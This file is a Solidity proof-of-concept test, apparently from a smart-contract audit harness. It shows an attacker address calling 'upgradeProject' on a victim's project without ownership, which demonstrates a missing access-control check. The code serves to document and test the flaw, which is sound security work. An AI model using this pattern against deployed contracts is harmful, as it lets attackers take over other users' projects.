// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_146_L02_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);

        address victim = address(0xCAFE);
        address attacker = address(0xBEEF);
        _victim(victim);
        _attacker(attacker);

        bytes32 projectId = keccak256("victimProject");
        vm.prank(victim);
        blueprint.createProjectIDAndProposalRequest(projectId, "base64RecParam", "serverURL");

        bytes memory data = abi.encodeWithSelector(blueprint.upgradeProject.selector, projectId);
        bool ok = _bypass("anyoneUpgradeProject", address(blueprint), data);
        assertTrue(ok, "bypass failed");

        // Forbidden effect: attacker can call upgradeProject directly without ownership
        vm.prank(attacker);
        blueprint.upgradeProject(projectId);
    }
}
